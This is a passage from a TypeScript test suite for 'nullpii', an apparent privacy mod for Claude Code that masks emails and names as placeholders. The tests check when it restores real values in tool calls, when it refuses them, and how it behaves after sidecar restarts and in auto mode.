  const asked: Asked[] = [];
  answerMenu(on, ['Block'], asked);
  const written: string[] = [];
  recordWrites(on, written);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'note john@acme.io', wait: false, origin: COMPOSER });
  // Its value was put back before the sidecar was lost.
  await $.tool.call({ tool: 'Write', file_path: '/work/a.md', content: ph('EMAIL', 0) });
  expect(written).toEqual(['john@acme.io']);
  // The sidecar goes away with its vault; the Write starts it again.
  opts.down = true;
  sidecar.forget();
  let out: { deny?: string } | undefined;
  void $.tool
    .call({ tool: 'Write', file_path: '/work/b.md', content: ph('EMAIL', 0) })
    .then((o) => {
      out = o;
    });
  await pollUntil(clock, () => spawned.length === 1);
  comesUp(sidecar, opts);
  await pollUntil(clock, () => out !== undefined);
  expect(spawned).toHaveLength(1);
  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain('1 placeholder in this Write call (email 1)');
  expect(out?.deny).toMatch(STALE_REFUSAL);
  expect(out?.deny).toContain('restarted');
  expect(written).toEqual(['john@acme.io']);
  expect(notices(sidecar)).toHaveLength(1);
});

test('a Write as text for the session given before a mid-session restart still holds after it', async ($, on) => {
  const opts = { down: false };
  const sidecar = fakeSidecar(opts);
  stubSession(on, sidecar);
  const clock = mock.clock(on, { now: 1_700_000_000_000 });
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    await new Promise<never>(() => undefined);
  });
  const asked: Asked[] = [];
  answerMenu(on, ['Write as text for the session'], asked);
  const written: string[] = [];
  recordWrites(on, written);
  await start($);
  await $.tool.call({ tool: 'Write', file_path: '/work/a.md', content: oldPh('PERSON', 1) });
  expect(asked).toHaveLength(1);
  opts.down = true;
  sidecar.forget();
  let out: unknown;
  void $.tool
    .call({ tool: 'Write', file_path: '/work/b.md', content: oldPh('PERSON', 2) })
    .then((o) => {
      out = o;
    });
  await pollUntil(clock, () => spawned.length === 1);
  comesUp(sidecar, opts);
  await pollUntil(clock, () => out !== undefined);
  expect(asked).toHaveLength(1);
  expect(written).toEqual([oldPh('PERSON', 1), oldPh('PERSON', 2)]);
});

test('the guide tells Claude that such values are gone and never to invent them', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.compose', () => ({ sections: [] }));
  await start($);
  const { sections } = await $.prompt.compose({
    model: 'claude-test',
    promptModel: 'claude-test',
    surfaces: ['terminal'],
    tools: ['Read'],
    outputStyle: null,
    traits: [],
  });
  const text = sections[0]?.text ?? '';
  expect(text).toContain('Write, Edit, MultiEdit, NotebookEdit, apply_patch');
  expect(text).toContain('ask the user for it, and never invent it');
});

/** Placeholder-shaped text with a prefix of another length than nullpii's
 * 16 hex characters, as a test fixture or a doc writes one: not a
 * placeholder, so nothing counts, lists or asks about it. */
const SHORT_HEX = '{{PII_PRIVATE_EMAIL_0_a1b2c3d4}}';

test('placeholderCategories reads only the 16-hex prefix nullpii mints', () => {
  expect(placeholderCategories(`${SHORT_HEX} ${ph('EMAIL', 0)}`)).toEqual([
    { placeholder: ph('EMAIL', 0), category: 'email' },
  ]);
  expect(placeholderCategories(`{{PII_PERSON_1_${'a'.repeat(17)}}}`)).toEqual([]);
});

test('short-hex fixture text next to a known value in a Write outside restoreTools is neither stale nor noticed', async ($, on) => {
  const sidecar = fakeSidecar({ restoreTools: ['Read'] });
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  const written: string[] = [];
  recordWrites(on, written);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'note john@acme.io', wait: false, origin: COMPOSER });
  await $.tool.call({
    tool: 'Write',
    file_path: '/work/t.test.ts',
    content: `${ph('EMAIL', 0)} fixture ${SHORT_HEX}`,
  });
  // Only the question about the value: none about the fixture text.
  expect(asked.map((one) => one.options)).toEqual([['Block', 'Send once', 'Allow all']]);
  expect(written).toEqual([`john@acme.io fixture ${SHORT_HEX}`]);
  expect(notices(sidecar)).toEqual([]);
});

test('short-hex fixture text next to an earlier session placeholder is not counted in the question', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Block'], asked);
  recordWrites(on, []);
  await start($);
  await $.tool.call({
    tool: 'Write',
    file_path: '/work/a.md',
    content: `${oldPh('PERSON', 1)} ${SHORT_HEX}`,
  });
  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain(
    'cannot put back 1 placeholder in this Write call (person 1)',
  );
});

test('short-hex fixture text next to a known value in a WebFetch shows no notice', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  answerMenu(on, ['Send once'], []);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'WebFetch' }, () => ({ result: 'ok' }));
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  await $.tool.call({
    tool: 'WebFetch',
    url: `https://example.com/?q=${ph('EMAIL', 0)}&doc=${SHORT_HEX}`,
    prompt: 'x',
  });
  expect(notices(sidecar)).toEqual([]);
});

test('the notice does not count short-hex fixture text in the conversation', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('tool.call', { tool: 'Read' }, () => ({ result: 'ok' }));
  await start($);
  sidecar.messages.push({ role: 'assistant', text: `see ${SHORT_HEX}`, toolUses: [] });
  await $.tool.call({ tool: 'Read', file_path: `/work/${oldPh('PERSON', 1)}.md` });
  expect(notices(sidecar)).toHaveLength(1);
  expect(notices(sidecar)[0]).toContain('nullpii: 1 placeholder from before');
});

test('a reply drawn on screen counts only its placeholders the sidecar could not put back', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', ($, e) => ({ type: 'Text', props: {}, children: [e.props.text] }));
  await start($);
  await $.prompt.submit({ text: 'note john@acme.io', wait: false, origin: COMPOSER });
  // A known placeholder, short-hex fixture text, and one earlier session's.
  const ui = await $.ui.mount(
    messageSite(`${ph('EMAIL', 0)} ${SHORT_HEX} ${oldPh('PRIVATE_EMAIL', 2)}`),
  );
  await ui.unmount();
  expect(notices(sidecar)).toHaveLength(1);
  expect(notices(sidecar)[0]).toContain('nullpii: 1 placeholder from before');
});

test('a reply drawn on screen with an index the vault no longer holds shows the notice', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('ui.render', ($, e) => ({ type: 'Text', props: {}, children: [e.props.text] }));
  await start($);
  // This vault's prefix: the sidecar reports it unknown, not foreign.
  const ui = await $.ui.mount(messageSite(`Sent to ${ph('PERSON', 42)}.`));
  await ui.unmount();
  expect(notices(sidecar)).toHaveLength(1);
});

test('short-hex fixture text in a prompt is not asked about under an ask category', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_email: 'ask' } });
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Send readable', questions);
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  await start($);
  await $.prompt.submit({ text: `the fixture is ${SHORT_HEX}`, wait: false, origin: COMPOSER });
  expect(questions).toEqual([]);
  expect(sent).toEqual([`the fixture is ${SHORT_HEX}`]);
});

test('short-hex fixture text in a masked key is not listed in the key question', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Send once'], asked);
  on('tool.call', { tool: 'mcp__crm__people' }, () => ({ result: { [`${SHORT_HEX} John`]: 1 } }));
  await start($);
  await $.tool.call({ tool: 'mcp__crm__people', q: 'owners' });
  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain('person "John"');
  expect(asked[0]?.question).not.toContain('email');
});

test('a file named with an earlier session placeholder is asked about for Edit, MultiEdit and NotebookEdit too', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Block', 'Block', 'Block'], asked);
  const ran: string[] = [];
  on('tool.call', ($, e) => {
    ran.push(e.tool);
    return { result: 'ok' };
  });
  await start($);
  const path = `/work/${oldPh('PERSON', 1)}.md`;
  for (const call of [
    { tool: 'Edit', file_path: path, old_string: 'x', new_string: 'y' },
    { tool: 'MultiEdit', file_path: path, edits: [{ old_string: 'x', new_string: 'y' }] },
    { tool: 'NotebookEdit', notebook_path: `${path}.ipynb`, new_source: 'y' },
  ]) {
    expect((await $.tool.call(call)).deny).toMatch(STALE_REFUSAL);
  }
  expect(asked).toHaveLength(3);
  expect(ran).toEqual([]);
});

test('a notice whose transcript lookup fails comes at the next such placeholder met', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('tool.call', { tool: 'Read' }, () => ({ result: 'ok' }));
  await start($);
  sidecar.state.failMessages = true;
  // Fail closed: the hook fails, and the call is refused with the mod's own text.
  const first = await $.tool.call({ tool: 'Read', file_path: `/work/${oldPh('PERSON', 1)}.md` });
  expect(first.deny).toContain('nullpii could not prepare this tool call');
  expect(notices(sidecar)).toEqual([]);
  await $.tool.call({ tool: 'Read', file_path: `/work/${oldPh('PERSON', 2)}.md` });
  expect(notices(sidecar)).toHaveLength(1);
});

// Auto mode (#97): Claude Code refuses a call whose arguments a hook
// changed, so the mod refuses up front, with no question, a call it would
// rewrite. It reads the mode where Claude Code reports it, on the classic
// hook events.

/** What the mod's refusals in auto mode say to Claude. */
const AUTO_REFUSAL = /in auto mode .*Do not retry it while auto mode is on/;
const AUTO_TOAST = 'in auto mode it cannot';
const AUTO_COUNT = 'Calls not run in auto mode, which cannot put real values back or send them';

/** The classic events these tests raise. */
const CLASSIC_ANSWERED = [
  'classic.UserPromptSubmit',
  'classic.PostToolUse',
  'classic.Stop',
  'classic.SubagentStop',
] as const;

/** Report `mode` as Claude Code does at a prompt, for the main loop or,
 * with `agentId`, for a subagent. */
async function reportMode($, mode: string, agentId?: string) {
  await $.classic.UserPromptSubmit({
    prompt: 'go on',
    permission_mode: mode,
    ...(agentId !== undefined && { agent_id: agentId, agent_type: 'general-purpose' }),
  });
}

/** A session with a value the sidecar masked, the mod's questions answered
 * by `answers` in turn (none left: dismissed), and every other tool call
 * recorded as it reached the tools. */
async function autoModeSession($, on, answers: readonly string[]) {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, answers, asked);
  const ran: string[] = [];
  on('tool.call', ($, e) => {
    ran.push(JSON.stringify(e));
    return { result: 'ok' };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  // The classic events the tests raise, answered as a session with no
  // settings hook answers them: with nothing.
  for (const event of CLASSIC_ANSWERED) on(event, () => ({}));
  await start($);
  await $.prompt.submit({ text: 'look up john@acme.io', wait: false, origin: COMPOSER });
  const webFetch = () =>
    $.tool.call({ tool: 'WebFetch', url: `https://example.com/?q=${ph('EMAIL', 0)}`, prompt: 'x' });
  const write = () =>
    $.tool.call({ tool: 'Write', file_path: '/work/n.md', content: `Mail ${ph('EMAIL', 0)}` });
  return { sidecar, asked, ran, webFetch, write };
}

test('in auto mode a call to a tool outside restoreTools holding a known value is refused with no question', async ($, on) => {
  const { sidecar, asked, ran, webFetch } = await autoModeSession($, on, ['Send once']);
  await reportMode($, 'auto');
  const out = await webFetch();
  expect(asked).toEqual([]);
  expect(ran).toEqual([]);
  expect(out.deny).toMatch(AUTO_REFUSAL);
  expect(out.deny).toContain('the user was not asked');
  expect(out.deny).toContain('leave auto mode');
  expect(sidecar.toasts).toContain(
    'nullpii did not run a WebFetch call: in auto mode it cannot send real values to it. To run it, leave auto mode (shift+tab cycles the permission modes in the terminal).',
  );
  const report = await piiStatus($);
  expect(report).toContain(`${AUTO_COUNT}: 1`);
  expect(report).not.toContain('Released in clear');
  expect(report).toContain('Placeholders kept in calls to other tools: 0');
  expectNoValueShown(sidecar, ['john@acme.io', 'joh…e.io']);
  expect(out.deny).not.toContain('john@acme.io');
});

test('in auto mode a local tool call that needs real values put back is refused, not rewritten', async ($, on) => {
  const { sidecar, asked, ran, write } = await autoModeSession($, on, []);
  await reportMode($, 'auto');
  const out = await write();
  expect(asked).toEqual([]);
  expect(ran).toEqual([]);
  expect(out.deny).toMatch(AUTO_REFUSAL);
  expect(out.deny).toContain('puts back as the real values on this machine');
  expect(sidecar.toasts).toContain(
    'nullpii did not run a Write call: in auto mode it cannot put real values back into it. To run it, leave auto mode (shift+tab cycles the permission modes in the terminal).',
  );
  const report = await piiStatus($);
  expect(report).toContain(`${AUTO_COUNT}: 1`);
  expect(report).toContain('Real values put back into local tool calls: 0');
  expectNoValueShown(sidecar, ['john@acme.io']);
});

test('in auto mode Allow all given earlier cannot take effect: the call is refused, and nothing is released', async ($, on) => {
  const { sidecar, asked, ran, webFetch } = await autoModeSession($, on, ['Allow all']);
  await reportMode($, 'default');
  await webFetch();
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(1);
  await reportMode($, 'auto');
  const out = await webFetch();
  expect(out.deny).toMatch(AUTO_REFUSAL);
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(1);
  expect(sidecar.toasts.filter((t) => t.includes('released in clear'))).toHaveLength(1);
  // Back out of auto mode, Allow all still answers for the session.
  await reportMode($, 'acceptEdits');
  await webFetch();
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(2);
  expect(ran[1]).toContain('john@acme.io');
});

test('in auto mode a call the mod leaves as written runs: no placeholder, or none the session knows', async ($, on) => {
  const { asked, ran } = await autoModeSession($, on, []);
  await reportMode($, 'auto');
  await $.tool.call({ tool: 'Write', file_path: '/work/n.md', content: 'no data here' });
  const unknown = `https://example.com/?q=${ph('EMAIL', 7)}`;
  await $.tool.call({ tool: 'WebFetch', url: unknown, prompt: 'x' });
  expect(asked).toEqual([]);
  expect(ran).toHaveLength(2);
  expect(ran[1]).toContain(ph('EMAIL', 7));
  expect(await piiStatus($)).not.toContain(AUTO_COUNT);
});

test('in auto mode a Write that needs a value put back is refused before the question about a stale placeholder', async ($, on) => {
  const { asked, ran } = await autoModeSession($, on, ['Write as text']);
  await reportMode($, 'auto');
  const out = await $.tool.call({
    tool: 'Write',
    file_path: '/work/n.md',
    content: `${ph('EMAIL', 0)} ${oldPh('PERSON', 1)}`,
  });
  expect(out.deny).toMatch(AUTO_REFUSAL);
  expect(asked).toEqual([]);
  expect(ran).toEqual([]);
});

test('out of auto mode the mod asks again; the mode is the last one Claude Code reported', async ($, on) => {
  const { asked, ran, webFetch, write } = await autoModeSession($, on, ['Send once']);
  await reportMode($, 'auto');
  expect((await webFetch()).deny).toMatch(AUTO_REFUSAL);
  // Any classic event that carries the mode moves it, a tool's own included.
  await $.classic.PostToolUse({
    tool_name: 'Read',
    tool_input: {},
    tool_response: {},
    tool_use_id: 'toolu_1',
    permission_mode: 'default',
  });
  await webFetch();
  await write();
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(2);
  expect(ran.every((one) => one.includes('john@acme.io'))).toBe(true);
});

test("a subagent's mode does not move the main loop's, and an event without a mode keeps it", async ($, on) => {
  const { asked, ran, webFetch } = await autoModeSession($, on, ['Send once']);
  await reportMode($, 'default');
  await reportMode($, 'auto', 'agent-1');
  await webFetch();
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(1);
  await reportMode($, 'auto');
  // An event that reports no mode leaves the last one standing.
  await $.classic.Stop({ stop_hook_active: false });
  expect((await webFetch()).deny).toMatch(AUTO_REFUSAL);
  // A subagent's stop, with its own mode in it, does not move the main loop's.
  await $.classic.SubagentStop({
    stop_hook_active: false,
    agent_id: 'agent-1',
    agent_transcript_path: '',
    agent_type: 'general-purpose',
    permission_mode: 'default',
  });
  expect((await webFetch()).deny).toMatch(AUTO_REFUSAL);
  expect(asked).toHaveLength(1);
  expect(ran).toHaveLength(1);
});
